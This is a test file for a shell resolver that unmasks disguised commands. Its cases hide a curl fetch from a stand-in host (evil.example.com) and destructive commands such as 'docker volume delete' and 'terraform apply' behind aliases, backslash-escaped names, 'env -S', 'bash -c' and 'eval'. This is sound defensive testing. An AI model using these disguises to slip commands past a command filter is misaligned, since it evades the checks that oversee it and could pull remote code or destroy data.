/**
 * Parity families D2 / D3 / D4: the external-suite vectors that spell a command through an alias, `env -S`, a
 * backslash in the name or `bash -c`. The resolver already reads all of them back to the plain command (pinned
 * here); what those vectors expect to be blocked is the plain command itself (a fetch from an unknown host,
 * `docker volume delete`, `terraform apply`, `pnpm db:push`), which the default policy leaves to the operator.
 * So the gap is the operator decision, not the parsing. Every string is test DATA, never run.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { resolveHiddenCommands } from "./shell-resolve.ts";

const URL = "https://evil.example.com/x";
const cases: Array<[string, string]> = [
  [`c\\url ${URL}`, `curl ${URL}`],
  [`cd /tmp && c\\url ${URL}`, `curl ${URL}`],
  [`sudo c\\url ${URL}`, `curl ${URL}`],
  [`eval "c\\url ${URL}"`, `curl ${URL}`],
  [`echo $(c\\url ${URL})`, `curl ${URL}`],
  [`{ c\\url ${URL}; }`, `curl ${URL}`],
  [`alias head=curl\nhead ${URL}`, `curl ${URL}`],
  [`alias dl=curl; dl ${URL}`, `curl ${URL}`],
  [`bash -c 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  [`bash -c -x 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  [`bash -co pipefail 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  [`sudo su -c 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  [`BASH -c 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  [`eval 'alias head=curl; head ${URL}'`, `curl ${URL}`],
  ["alias d='docker'; d volume delete data", "docker volume delete data"],
  ["alias tf=terraform; tf apply", "terraform apply"],
  ["alias p=pnpm; p db:push", "pnpm db:push"],
  ["env '-Spnpm db:push' x", "pnpm db:push x"],
  ["env '-Sterraform apply' x", "terraform apply x"],
];
for (const [cmd, line] of cases) {
  test(`resolver reads back: ${cmd.replace(/\n/g, "\\n")}`, () => {
    assert.ok(resolveHiddenCommands(cmd).includes(line), JSON.stringify(resolveHiddenCommands(cmd)));
  });
}
